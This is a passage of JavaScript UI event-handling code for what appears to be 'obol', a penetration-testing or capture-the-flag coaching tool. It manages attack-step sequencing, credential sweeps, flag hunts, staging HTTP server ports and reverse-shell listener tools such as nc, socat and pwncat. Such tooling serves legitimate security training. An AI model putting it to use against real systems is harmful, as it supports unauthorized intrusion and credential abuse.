      var term = wrap.querySelector('.ns-ex-term');
      var open = !wrap.classList.contains('open');
      wrap.classList.toggle('open', open);
      if (term) { if (open) term.removeAttribute('hidden'); else term.setAttribute('hidden', ''); }
      t.setAttribute('aria-expanded', open ? 'true' : 'false');
      try { localStorage.setItem('obol.show-example', open ? '1' : '0'); } catch (x) {}
      // apply the new preference to any other example blocks on screen without a full re-render
      Array.prototype.forEach.call(mount.querySelectorAll('.ns-ex'), function (w) {
        if (w === wrap) return;
        var tm = w.querySelector('.ns-ex-term'), bt = w.querySelector('.ns-ex-toggle');
        w.classList.toggle('open', open);
        if (tm) { if (open) tm.removeAttribute('hidden'); else tm.setAttribute('hidden', ''); }
        if (bt) bt.setAttribute('aria-expanded', open ? 'true' : 'false');
      });
    });

    U.on(mount, 'click', '[data-pillar-tab]', function (e, t) {
      var tabKey = t.getAttribute('data-pillar-tab');
      if (!tabKey) return;
      _manualPillarMoveId = nsSel.id;
      try { sessionStorage.setItem('obol.pillar-tab', tabKey); } catch (x) {}
      var canvas = mount.querySelector('#ns-canvas');
      if (!canvas) return;
      Array.prototype.forEach.call(canvas.querySelectorAll('.anatomy-tab-btn'), function (btn) {
        var isThis = btn.getAttribute('data-pillar-tab') === tabKey;
        btn.classList.toggle('on', isThis);
        btn.setAttribute('aria-selected', isThis ? 'true' : 'false');
      });
      Array.prototype.forEach.call(canvas.querySelectorAll('[data-pillar-section]'), function (sec) {
        var secKey = sec.getAttribute('data-pillar-section');
        if (tabKey === 'all' || secKey === tabKey) {
          sec.removeAttribute('hidden');
        } else {
          sec.setAttribute('hidden', '');
        }
      });
      var body = canvas.querySelector('.ns-canvas-body');
      if (body) body.scrollTop = 0;
    });

    // Pillar 6: Sequence micro-stepper, SOCKS unwrap toggle, HTML form picker, and CLI/Burp mode switcher
    function setSequenceStep(actionId, stepIdx, isManualReview) {
      if (!actionId || isNaN(stepIdx)) return;
      var seqMove = moveById(OBOL.packs.actions(), actionId, freshCtx());
      var keepOnHost = !!(seqMove && seqMove.onhost_stepper && !isGuidedStepperMove(seqMove));
      nsSel.id = actionId;
      nsSel.idx = stepIdx;
      nsSel.userCmd = !!isManualReview;
      nsSel.manualReviewStep = isManualReview ? stepIdx : -1;
      nsSel.seqAdvancedInSession = nsSel.seqAdvancedInSession || {};
      nsSel.seqAdvancedInSession[actionId] = true;
      nsSel.userLocus = keepOnHost;
      if (keepOnHost) nsSel.locus = 'onhost';
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.seqStepByAction = eng.ui.seqStepByAction || {};
        eng.ui.seqStepByAction[actionId] = stepIdx;
      }, 'ui');
      OBOL.router.render();
    }
    U.on(mount, 'click', '[data-seq-next]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      setSequenceStep(t.getAttribute('data-action') || nsSel.id, parseInt(t.getAttribute('data-seq-next'), 10), false);
    });
    U.on(mount, 'click', '[data-seq-goto]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      setSequenceStep(t.getAttribute('data-action') || nsSel.id, parseInt(t.getAttribute('data-seq-goto'), 10), true);
    });
    function applyMethodVariantSelection(card, actId, rawGoto) {
      if (rawGoto == null || rawGoto === '') rawGoto = '0';
      if (card) {
        var cTgt = card.getAttribute('data-context-target');
        if (cTgt) nsSel.target = cTgt;
      }
      nsSel.id = actId;
      nsSel.userCmd = true;
      if (rawGoto === 'batch') {
        nsSel.batchSelected = true;
        nsSel.idx = 0;
        nsSel.manualMethodStep = -1;
        nsSel.individualCredFocus = null;
        nsSel.individualCredTarget = null;
        OBOL.store.update(function (eng) {
          if (eng.ui && eng.ui.methodStepByAction) delete eng.ui.methodStepByAction[actId];
          if (eng.ui && eng.ui.methodKeyByAction) delete eng.ui.methodKeyByAction[actId];
        }, 'ui');
      } else {
        var nextIdx = parseInt(rawGoto, 10);
        if (isNaN(nextIdx) || nextIdx < 0) nextIdx = 0;
        nsSel.batchSelected = false;
        nsSel.idx = nextIdx;
        nsSel.manualMethodStep = nextIdx;
        var stepCtx = freshCtx();
        var clickedMove = moveById(OBOL.packs.actions(), actId, stepCtx);
        var clickedCmd = clickedMove && clickedMove.commands ? clickedMove.commands[nextIdx] : null;
        var clickedMethod = (clickedCmd && clickedCmd.method) ? String(clickedCmd.method) : '';
        var clickedTgt = (card && card.getAttribute('data-context-target')) || nsSel.target || (stepCtx && stepCtx.targetIp) || '';
        var stepRegisteredPort = false;
        OBOL.store.update(function (eng) {
          eng.ui = eng.ui || {};
          eng.ui.methodStepByAction = eng.ui.methodStepByAction || {};
          eng.ui.methodStepByAction[actId] = {
            idx: nextIdx,
            actLen: Array.isArray(eng.activities) ? eng.activities.length : 0,
            target: clickedTgt,
            batchSelected: false
          };
          eng.ui.methodKeyByAction = eng.ui.methodKeyByAction || {};
          if (clickedMethod) {
            eng.ui.methodKeyByAction[actId] = { method: clickedMethod, target: clickedTgt };
          } else {
            delete eng.ui.methodKeyByAction[actId];
          }
          if (nextIdx > 0 && clickedMove && Array.isArray(clickedMove.commands) && clickedCmd
              && OBOL.ports && typeof OBOL.ports.registerCommandHttpServer === 'function') {
            var effStepTgt = clickedTgt || eng.activeTarget || (eng.params && eng.params.target) || '';
            var tFacts = (effStepTgt && OBOL.store && typeof OBOL.store.factSetForTarget === 'function')
              ? OBOL.store.factSetForTarget(effStepTgt)
              : (eng.facts || []);
            var clickedStepNum = Number(clickedCmd.method_step || (nextIdx + 1));
            for (var pi = 0; pi < nextIdx; pi++) {
              var prev = clickedMove.commands[pi];
              if (!prev || !clickedMethod || String(prev.method || '') !== clickedMethod) continue;
              if (!(Number(prev.method_step || 0) < clickedStepNum)) continue;
              var prevRunStr = String(prev.run || '');
              if (!/(?:http\.server|SimpleHTTPServer|updog|php\s+-S)/i.test(prevRunStr)) continue;
              var tokDefM = /\{\{(?:lhttp_port|http_port|stage_port|attacker_port)\|(\d{1,5})\}\}/i.exec(prevRunStr);
              var litPortM = /(?:http\.server|SimpleHTTPServer)(?:\s+(?:--directory|-d)\s+[^\s;|&"']+)?\s+(\d{1,5})\b|\bphp\s+-S\s+[^:\s]+:(\d{1,5})\b|\bupdog\b[^\r\n]*?(?:-p|--port)\s+(\d{1,5})\b/i.exec(prevRunStr);
              var stHttpPort = '';
              if (OBOL.command && typeof OBOL.command.resolveStagingHttpState === 'function') {
                var stHttpRes = OBOL.command.resolveStagingHttpState(eng, tFacts, eng.params || {}, { action: clickedMove, command: prevRunStr, target: effStepTgt });
                if (stHttpRes && stHttpRes.port) stHttpPort = String(stHttpRes.port);
              }
              var resolvedStagePort = (eng.ui && eng.ui.stagingPortByAction && eng.ui.stagingPortByAction[actId])
                || (tokDefM && tokDefM[1])
                || (litPortM && (litPortM[1] || litPortM[2] || litPortM[3]))
                || stHttpPort
                || '';
              if (OBOL.ports.registerCommandHttpServer(eng, prevRunStr, { stagePort: resolvedStagePort, target: effStepTgt })) {
                stepRegisteredPort = true;
              }
            }
          }
        }, 'ui');
        if (stepRegisteredPort && OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      }
      if (card) {
        refreshCardSweep(card, actId);
      } else {
        OBOL.router.render();
      }
    }
    U.on(mount, 'click', '[data-method-goto]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card');
      var actId = t.getAttribute('data-action') || (card && card.getAttribute('data-action')) || nsSel.id;
      applyMethodVariantSelection(card, actId, t.getAttribute('data-method-goto'));
    });
    U.on(mount, 'click', '[data-variant-select]', function (e) {
      if (e.stopPropagation) e.stopPropagation();
    });
    U.on(mount, 'change', '[data-variant-select]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card');
      var actId = t.getAttribute('data-variant-select') || (card && card.getAttribute('data-action')) || nsSel.id;
      applyMethodVariantSelection(card, actId, t.value);
    });
    U.on(mount, 'click', '[data-method-all]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card');
      var actId = t.getAttribute('data-action') || (card && card.getAttribute('data-action')) || nsSel.id;
      var dKey = t.getAttribute('data-method-all') || '';
      if (!dKey) return;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.openDrawers = eng.ui.openDrawers || {};
        if (eng.ui.openDrawers[dKey]) delete eng.ui.openDrawers[dKey];
        else eng.ui.openDrawers[dKey] = true;
      }, 'ui');
      if (card) {
        refreshCardSweep(card, actId);
      } else {
        OBOL.router.render();
      }
    });
    function applyActionStagingPort(actId, rawPort, card) {
      var n = parseInt(String(rawPort == null ? '' : rawPort).trim(), 10);
      if (isNaN(n) || n < 1 || n > 65535 || !actId) return;
      var cleanPt = String(n);
      var actObj = moveById(OBOL.packs.actions(), actId, freshCtx());
      var isAdHocTmpAction = !!(actObj && Array.isArray(actObj.commands) && actObj.commands.some(function (c) {
        return c && c.method === 'http' && /(?:--directory|-d)\s+['"]?\/tmp\/|\bcd\s+['"]?\/tmp\//i.test(String(c.run || ''));
      }));
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.stagingPortByAction = eng.ui.stagingPortByAction || {};
        eng.ui.stagingPortByAction[actId] = cleanPt;
        if (!isAdHocTmpAction && OBOL.ports && typeof OBOL.ports.selectCardPort === 'function') {
          OBOL.ports.selectCardPort(eng, 'staging', cleanPt);
        }
      }, 'ui');
      if (card) {
        refreshCardSweep(card, actId);
      } else {
        OBOL.router.render();
      }
    }
    U.on(mount, 'click', '[data-stage-port]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card');
      var actId = t.getAttribute('data-action') || (card && card.getAttribute('data-action')) || nsSel.id;
      applyActionStagingPort(actId, t.getAttribute('data-stage-port'), card);
    });
    U.on(mount, 'change', '[data-stage-port-custom]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var card = t.closest('.ns-card');
      var actId = t.getAttribute('data-stage-port-custom') || (card && card.getAttribute('data-action')) || nsSel.id;
      applyActionStagingPort(actId, t.value, card);
    });
    U.on(mount, 'keydown', '[data-stage-port-custom]', function (e, t) {
      if (e.key === 'Enter') {
        if (e.preventDefault) e.preventDefault();
        if (e.stopPropagation) e.stopPropagation();
        var card = t.closest('.ns-card');
        var actId = t.getAttribute('data-stage-port-custom') || (card && card.getAttribute('data-action')) || nsSel.id;
        applyActionStagingPort(actId, t.value, card);
      }
    });
    U.on(mount, 'click', '[data-toggle-socks]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var tIp = t.getAttribute('data-toggle-socks') || (((OBOL.store.active() || {}).params || {}).target) || 'default';
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.unwrapSocksByTarget = eng.ui.unwrapSocksByTarget || {};
        eng.ui.unwrapSocksByTarget[tIp] = !eng.ui.unwrapSocksByTarget[tIp];
      }, 'ui');
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-select-web-origin]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var chosenOrigin = t.getAttribute('data-select-web-origin') || '';
      var tIp = t.getAttribute('data-target-ip') || (((OBOL.store.active() || {}).params || {}).target) || 'default';
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.selectedWebOriginByTarget = eng.ui.selectedWebOriginByTarget || {};
        eng.ui.selectedWebOriginByTarget[tIp] = chosenOrigin;
      }, 'ui');
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-select-form]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var formIdx = parseInt(t.getAttribute('data-select-form'), 10) || 0;
      var tIp = t.getAttribute('data-target-ip') || (((OBOL.store.active() || {}).params || {}).target) || 'default';
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.selectedFormByTarget = eng.ui.selectedFormByTarget || {};
        eng.ui.selectedFormByTarget[tIp] = formIdx;
      }, 'ui');
      OBOL.router.render();
    });
    U.on(mount, 'click', '[data-web-mode]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var mode = t.getAttribute('data-web-mode') || 'cli';
      var actId = t.getAttribute('data-action') || nsSel.id || '';
      if (actId) {
        nsSel.id = actId;
        _manualPillarMoveId = actId;
        OBOL.store.update(function (eng) {
          eng.ui = eng.ui || {};
          eng.ui.burpModeByAction = eng.ui.burpModeByAction || {};
          eng.ui.burpModeByAction[actId] = mode;
        }, 'ui');
      }
      try { sessionStorage.setItem('obol.pillar-tab', mode === 'burp' ? 'burp' : 'p1'); } catch (_e) {}
      OBOL.router.render();
    });
    if (OBOL.burpCopilot && typeof OBOL.burpCopilot.bindEvents === 'function') {
      OBOL.burpCopilot.bindEvents(mount, {
        onRepaint: function () { repaintCanvas(); },
        onIngested: function () { OBOL.router.render(); },
        onVerifiedWin: function () { OBOL.router.render(); }
      });
    }
    U.on(mount, 'keydown', '.anatomy-tab-btn', function (e, t) {
      if (e.key === 'ArrowRight' || e.key === 'ArrowLeft') {
        var tabs = Array.prototype.slice.call(mount.querySelectorAll('.anatomy-tabs .anatomy-tab-btn'));
        var idx = tabs.indexOf(t);
        if (idx >= 0) {
          e.preventDefault();
          var nextIdx = e.key === 'ArrowRight' ? (idx + 1) % tabs.length : (idx - 1 + tabs.length) % tabs.length;
          tabs[nextIdx].focus();
          tabs[nextIdx].click();
        }
      }
    });
    // dismiss blocker fact via diagnostic fix card
    U.on(mount, 'click', '[data-dismiss-blocker]', function (e, t) {
      var k = t.getAttribute('data-dismiss-blocker');
      if (k && OBOL.store && OBOL.store.retractFactKind) {
        OBOL.store.retractFactKind(k, t.getAttribute('data-fact-scope'));
        U.toast('Diagnostic resolved');
        OBOL.router.render();
      }
    });
    // mark done
    U.on(mount, 'click', '[data-mass-sweep-paste]', function (e, t) {
      var cmd = t.getAttribute('data-cmd') || '';
      var tgt = t.getAttribute('data-target-ip') || '';
      if (OBOL.quickpaste && typeof OBOL.quickpaste.open === 'function') {
        OBOL.quickpaste.open({
          command: cmd,
          actionId: 'validate-credential',
          locus: 'remote',
          label: 'Mass Credential Sweep',
          target: tgt
        });
      }
    });
    U.on(mount, 'click', '[data-cred-select]', function (e, t) {
      if (e.stopPropagation) e.stopPropagation();
      var cid = t.getAttribute('data-cred-select') || '';
      if (!cid || !OBOL.context || !OBOL.store) return;
      var card = t.closest('.ns-card');
      var eng = OBOL.store.active();
      var tgt = (OBOL.store.activeTarget && OBOL.store.activeTarget())
        || (card && card.getAttribute('data-context-target'))
        || (eng && eng.params && eng.params.target) || '';
      OBOL.store.update(function (e2) {
        OBOL.context.select(e2, cid, tgt, { manual: true });
        if (e2.ui && e2.ui.methodStepByAction) delete e2.ui.methodStepByAction['validate-credential'];
        if (e2.ui && e2.ui.methodKeyByAction) delete e2.ui.methodKeyByAction['validate-credential'];
      }, 'credential-selection');
      nsSel.userCmd = false;
      nsSel.batchSelected = false;
      nsSel.manualMethodStep = -1;
      nsSel.individualCredFocus = cid;
      nsSel.individualCredTarget = tgt;
      if (OBOL.router && OBOL.router.render) OBOL.router.render();
    });
    U.on(mount, 'click', '[data-bh-card-upload]', function (e, t) {
      var wrap = t.closest('.ns-bh-upload-callout') || t.closest('.ns-card');
      var inp = wrap && wrap.querySelector('.bh-card-file-input');
      if (inp) inp.click();
    });
    mount.addEventListener('change', function (e) {
      var inp = e.target && e.target.closest ? e.target.closest('.bh-card-file-input') : null;
      if (!inp || !inp.files || !inp.files.length) return;
      var files = Array.prototype.slice.call(inp.files);
      var loader = (OBOL.lazy && typeof OBOL.lazy.loadGroup === 'function')
        ? OBOL.lazy.loadGroup('domain')
        : Promise.resolve(true);
      loader.then(function () {
        if (OBOL.routes && OBOL.routes.domain && typeof OBOL.routes.domain.ingestFileList === 'function') {
          OBOL.routes.domain.ingestFileList(files);
        }
      });
    });
    U.on(mount, 'click', '.btn-done', function (e, t) {
      var id = t.getAttribute('data-action');
      var card = t.closest('.ns-card');
      var tIp = t.getAttribute('data-target-ip') || (card && card.getAttribute('data-context-target')) || '';
      var curEngBtn = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
      var swNotice = _autoFocusSwitchNotice || (curEngBtn && curEngBtn.ui && curEngBtn.ui.lastAutoFocusSwitch) || null;
      if (swNotice && swNotice.at && (Date.now() - swNotice.at) < 1500) {
        U.toast('Target just switched to ' + (tIp || swNotice.toIp || 'target') + ' - click again to confirm');
        return;
      }
      if (id === 'nmap-vuln-scripts' || t.hasAttribute('data-sweep-dismiss')) {
        OBOL.store.setChecklist(id, 'done', '*');
        U.toast('Follow-up scan dismissed across scope');
      } else if (t.hasAttribute('data-flag-mark-na')) {
        var resolvedTip = tIp || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || (curEngBtn && curEngBtn.params && curEngBtn.params.target) || '';
        var naScope = resolvedTip ? ('host:' + resolvedTip) : 'engagement';
        var naKind = (id === 'flag-hunt-root-windows' || id === 'flag-hunt-root-linux')
          ? 'host.root_flag_sweep_complete'
          : 'host.user_flag_sweep_empty';
        var naVal = { completed: true, via: 'operator-mark-na' };
        var naFact = (OBOL.facts && typeof OBOL.facts.makeFact === 'function')
          ? OBOL.facts.makeFact({ kind: naKind, scope: naScope, value: naVal, state: OBOL.facts.ProofState.SUPPORTED, source: 'operator-na' })
          : { kind: naKind, scope: naScope, value: naVal, state: 'supported', source: 'operator-na' };
        if (OBOL.store && typeof OBOL.store.addFacts === 'function') {
          OBOL.store.addFacts([naFact], 'operator-na', resolvedTip || undefined);
        } else {
          OBOL.store.update(function (eng) {
            eng.facts = eng.facts || [];
            eng.facts.push(naFact);
          }, 'operator-na');
        }
        OBOL.store.setChecklist(id, 'done', resolvedTip || undefined);
        U.toast('Marked flag N/A on ' + (resolvedTip || 'target'));
        if (OBOL.coach && typeof OBOL.coach.maybeAutoFocusAfterSweep === 'function') {
          try { OBOL.coach.maybeAutoFocusAfterSweep({ quiet: true, facts: [naFact], actionId: id }); } catch (_e) {}
        }
      } else {
        OBOL.store.setChecklist(id, 'done', tIp || undefined);
        U.toast('Marked done, recomputing');
      }
      OBOL.router.render();
    });
    // copy working-directory setup command + unlock moves in one click
    U.on(mount, 'click', '.ws-copy-unlock', function (e, t) {
      var cmd = t.getAttribute('data-copy') || '';
      var flashTarget = (t.tagName === 'BUTTON' ? t : (t.querySelector && t.querySelector('button.ws-copy-unlock'))) || t;
      U.copy(cmd, flashTarget).then(function (ok) {
        OBOL.store.update(function (eng) { eng.ui = eng.ui || {}; eng.ui.wsScaffoldDone = true; }, 'ui');
        U.toast(ok ? 'Working directory command copied - moves unlocked!' : 'Moves unlocked', ok ? '' : 'err');
        OBOL.router.render();
      });
    });
    // dismiss / opt out of the workspace scaffold banner
    U.on(mount, 'click', '.ws-done', function () {
      OBOL.store.update(function (eng) { eng.ui = eng.ui || {}; eng.ui.wsScaffoldDone = true; }, 'ui');
      U.toast('Moves unlocked');
      OBOL.router.render();
    });
    // Persist open/closed state of "Show N More Ways" drawers across full re-renders.
    mount.addEventListener('toggle', function (e) {
      var det = e.target;
      if (!det || !det.getAttribute) return;
      var dKey = det.getAttribute('data-drawer-key');
      if (!dKey) return;
      var isOpenNow = !!det.open;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.openDrawers = eng.ui.openDrawers || {};
        if (isOpenNow) eng.ui.openDrawers[dKey] = true;
        else delete eng.ui.openDrawers[dKey];
      }, 'ui');
    }, true);
    // "Got It" on a Set Up First prep step: collapse it to one line (obol can't see your disk, so you tell
    // it the file is written). Keyed by content, so it re-appears if the file obol would write changes.
    U.on(mount, 'click', '.prep-done', function (e, t) {
      var key = t.getAttribute('data-prep'); if (!key) return;
      var cardEl = t.closest ? t.closest('.ns-card') : null;
      var cardTgt = (cardEl && cardEl.getAttribute && cardEl.getAttribute('data-context-target')) || '';
      var portsUpdated = false;
      OBOL.store.update(function (eng) {
        eng.ui = eng.ui || {};
        eng.ui.prepDone = eng.ui.prepDone || {};
        eng.ui.prepDone[key] = true;
        if (OBOL.ports && typeof OBOL.ports.reservePort === 'function') {
          var sm = /^stage-srv:(\d{1,5}):/.exec(key);
          if (sm) {
            var stagePt = OBOL.ports.cleanPort ? OBOL.ports.cleanPort(sm[1]) : sm[1];
            var stTgtIp = cardTgt || eng.activeTarget || '';
            if (stagePt) {
              OBOL.ports.reservePort(eng, stagePt, {
                status: 'in_use',
                role: 'http-staging',
                tool: 'HTTP Server',
                owner: 'python3 http.server',
                label: 'Arsenal HTTP Server',
                target: stTgtIp,
                servesArsenal: true,
                protected: false,
                reclaimable: false
              });
              portsUpdated = true;
            }
          } else {
            var lm = /^listener:[^:]*:([^:]*):(\d{1,5})$/.exec(key);
            if (lm) {
              var lsnTgt = (lm[1] && lm[1] !== 'host') ? lm[1] : (cardTgt || eng.activeTarget || '');
              var lsnPt = OBOL.ports.cleanPort ? OBOL.ports.cleanPort(lm[2]) : lm[2];
              var pState = OBOL.ports.ensure ? OBOL.ports.ensure(eng) : (eng.ports || {});
              var curEnt = (pState && pState.entries && lsnPt) ? pState.entries[lsnPt] : null;
              if (lsnPt && (!curEnt || curEnt.status === 'free' || curEnt.status === 'closed' || curEnt.reclaimable)) {
                var rawLsnTool = (eng.ui && eng.ui.listenerTool) || activeListenerToolId(eng) || 'penelope';
                var lsnToolMap = { penelope: 'Penelope', nc: 'nc', 'rlwrap-nc': 'nc', socat: 'socat', pwncat: 'pwncat' };
                var chosenToolLabel = lsnToolMap[rawLsnTool] || 'Penelope';
                OBOL.ports.reservePort(eng, lsnPt, {
                  status: 'listening',
                  role: 'shell-listener',
                  tool: chosenToolLabel,
                  owner: 'Shell Listener',
                  label: 'Listening' + (lsnTgt ? ' for ' + lsnTgt : ''),
                  target: lsnTgt,
                  protected: false,
                  reclaimable: false
                });
                portsUpdated = true;
              }
            }
          }
        }
      }, 'ui');
      if (portsUpdated && OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    // "Show" on a collapsed prep step: bring the full command back.
    U.on(mount, 'click', '.prep-undo', function (e, t) {
      var key = t.getAttribute('data-prep'); if (!key) return;
      OBOL.store.update(function (eng) { if (eng.ui && eng.ui.prepDone) delete eng.ui.prepDone[key]; }, 'ui');
      OBOL.router.render();
    });
    U.on(mount, "click", "[data-select-transfer-mode]", function (e, t) {
      e.stopPropagation();
      if (!OBOL.ports || typeof OBOL.ports.setTransferMode !== "function") return;
      var modeSpec = t.getAttribute("data-select-transfer-mode") || "";
      var card = t.closest(".ns-card");
      var tgtIp = t.getAttribute("data-target-ip") || (card && card.getAttribute("data-context-target")) || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || "";
      OBOL.store.update(function (eng) {
        OBOL.ports.setTransferMode(eng, modeSpec, tgtIp || null);
      }, "ports");
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    U.on(mount, "click", "[data-select-card-port]", function (e, t) {
      e.stopPropagation();
      var spec = t.getAttribute("data-select-card-port") || "";
      var parts = spec.split(":");
      if (parts.length < 2 || !OBOL.ports) return;
      var role = parts[0], portVal = parts[1];
      var card = t.closest(".ns-card");
      var tgtIp = t.getAttribute("data-target-ip") || (card && card.getAttribute("data-context-target")) || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || "";
      OBOL.store.update(function (eng) {
        OBOL.ports.selectCardPort(eng, role, portVal, tgtIp || null);
        if (role === "staging") {
          if (typeof OBOL.ports.setTransferMode === "function") {
            OBOL.ports.setTransferMode(eng, "http:" + portVal, tgtIp || null);
          } else {
            OBOL.ports.setPreferInBand(eng, false, tgtIp || null);
          }
        }
      }, "ports");
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    U.on(mount, "click", "[data-toggle-card-inband]", function (e, t) {
      e.stopPropagation();
      if (!OBOL.ports) return;
      var card = t.closest(".ns-card");
      var tgtIp = t.getAttribute("data-target-ip") || (card && card.getAttribute("data-context-target")) || (OBOL.store.activeTarget && OBOL.store.activeTarget()) || "";
      var curEng = OBOL.store.active();
      var tFacts = (tgtIp && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tgtIp) : (curEng && curEng.facts);
      var curPref = curEng && curEng.ports && curEng.ports.transferModeByTarget && tgtIp ? curEng.ports.transferModeByTarget[tgtIp] : "";
      var nowOn = (curPref === "inband") || (!curPref && OBOL.ports.shouldPreferInBand(curEng, tFacts, tgtIp));
      OBOL.store.update(function (eng) {
        if (typeof OBOL.ports.setTransferMode === "function") {
          OBOL.ports.setTransferMode(eng, nowOn ? "auto" : "inband", tgtIp || null);
        } else {
          OBOL.ports.setPreferInBand(eng, !nowOn, tgtIp || null);
        }
      }, "ports");
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      OBOL.router.render();
    });
    U.on(mount, "click", "[data-switch-conflict-port]", function (e, t) {
      e.stopPropagation();
      var spec = t.getAttribute("data-switch-conflict-port") || "";
      var parts = spec.split(":");
      if (parts.length < 2 || !OBOL.ports) return;
      var role = parts[0], portVal = parts[1];
      var scope = t.getAttribute("data-dismiss-scope") || "";
      OBOL.store.update(function (eng) {
        OBOL.ports.selectCardPort(eng, role, portVal);
      }, "ports");
      if (OBOL.store && OBOL.store.retractFactKind) {
        OBOL.store.retractFactKind("blocker.port_in_use", scope || undefined);
      }
      if (OBOL.ctxbar && OBOL.ctxbar.render) OBOL.ctxbar.render();
      U.toast("Switched " + role + " port to :" + portVal);
      OBOL.router.render();
    });
    // Listener tool selector pill inside a Start Listener prep step (persists choice across cards).
    U.on(mount, 'click', '.prep-listener-btn', function (e, t) {
      e.stopPropagation();
      var toolId = t.getAttribute('data-listener-tool');
      if (!toolId) return;
      try { if (typeof localStorage !== 'undefined' && localStorage) localStorage.setItem('obol.listener-tool', toolId); } catch (err) {}
      OBOL.store.update(function (eng) { eng.ui = eng.ui || {}; eng.ui.listenerTool = toolId; }, 'ui');
      OBOL.router.render();
    });
    // paste-back: toggle this move's inline ingestion box (no route jump - ingest right here)
    U.on(mount, 'click', '.btn-pasteback', function (e, t) {
      var art = t.closest('.ns-card') || t.closest('.move'); if (!art) return;
      var box = art.querySelector('.move-ingest'); if (!box) return;
      var open = box.hasAttribute('hidden');
      if (open) { box.removeAttribute('hidden'); } else { box.setAttribute('hidden', ''); }
      t.setAttribute('aria-expanded', open ? 'true' : 'false');
      if (open) { var ta = box.querySelector('.mi-text'); if (ta) ta.focus(); }
    });
  function extractToolName(cmd) {
    if (OBOL.ingest && (OBOL.ingest.extractTool || OBOL.ingest.extractToolName)) {
      return (OBOL.ingest.extractTool || OBOL.ingest.extractToolName)(cmd);
    }
    if (!cmd) return '';
    var toks = String(cmd).trim().split(/\s+/);
    var i = 0;
    while (i < toks.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(toks[i])) i++;
    if (i >= toks.length) return '';
    var first = toks[i].split('/').pop().toLowerCase().replace(/\.(py|exe)$/, '');
    if (first === 'sudo') {
      i++;
      while (i < toks.length) {
        var t = toks[i];
        if (t === '-l' || t === '--list') return 'sudo';
        if (t === '-u' || t === '-g' || t === '-U' || t === '-h') { i += 2; continue; }
        if (/^-[a-zA-Z]/.test(t)) { i++; continue; }
        return t.split('/').pop().toLowerCase().replace(/\.(py|exe)$/, '');
      }
      return 'sudo';
    }
    return first;
  }

  // inline ingest: parse this move's output, mint facts, advance the coach
  U.on(mount, 'click', '.mi-go', function (e, t) {
    var box = t.closest('.move-ingest'); if (!box) return;
    var ta = box.querySelector('.mi-text'), out = box.querySelector('.mi-result');
    var text = (ta && ta.value) || '';
    if (!text.trim()) { if (out) out.textContent = 'Paste the output first.'; return; }
    if (out) out.textContent = 'Reading…';
    t.disabled = true;
    OBOL.ingest.ensureParsers().then(function (okp) {
      if (!okp) { if (out) out.textContent = 'Parsers still loading, try again.'; t.disabled = false; return; }
      var tIp = t.getAttribute('data-target-ip') || '';
      clearAutoFocusNotice();
      var inputMove = moveById(OBOL.packs.actions(), box.getAttribute('data-action') || '', freshCtx());
      var inputObj = inputMove && inputMove.id === nsSel.id && inputMove.commands && inputMove.commands[nsSel.idx];
      var r = OBOL.ingest.run({ text: text, command: box.getAttribute('data-cmd') || '',
        actionId: box.getAttribute('data-action') || '', source: 'paste',
        scope: tIp ? ('host:' + tIp) : undefined, locus: box.getAttribute('data-locus') || nsSel.locus || 'remote', commandObj: inputObj || undefined });
      if (!r.ok) { if (out) out.textContent = r.reason === 'parsers' ? 'Parsers still loading, try again.' : 'Nothing to parse.'; t.disabled = false; return; }
      if (r.arsenal && r.arsenal.ok && !r.added) {
        U.toast('Loadout stocked ' + r.arsenal.present + ' tools, ' + r.arsenal.staged + ' staged');
        OBOL.router.render();
        return;
      }
      if (r.workspaceSync && r.workspaceSync.ok && !r.added) {
        U.toast(r.workspaceSync.confirmed + ' confirmed · ' + r.workspaceSync.adopted + ' new file' + (r.workspaceSync.adopted === 1 ? '' : 's') + ' adopted');
        OBOL.router.render();
        return;
      }
      if (r.targetsImported && r.targetsImported.ok) {
        U.toast((r.targetsImported.added || 0) + ' target' + (r.targetsImported.added === 1 ? '' : 's') + ' imported');
        OBOL.router.render();
        return;
      }
      // Ingestion owns outcome semantics. Keep unknown, partial, and environment failures
      // available rather than retiring a move from a zero-fact or generic error heuristic.
      var pastedActId = box.getAttribute('data-action') || '';
      var activeStepperNow = isStepperForLocus(inputMove, nsSel.locus);
      var pastedMethod = (inputObj && inputObj.method) ? String(inputObj.method) : '';
      var pastedMultiStep = !!(pastedMethod && inputMove && Array.isArray(inputMove.commands)
        && inputMove.commands.some(function (mc) { return mc && mc.method === pastedMethod && mc.method_step > 1; }));
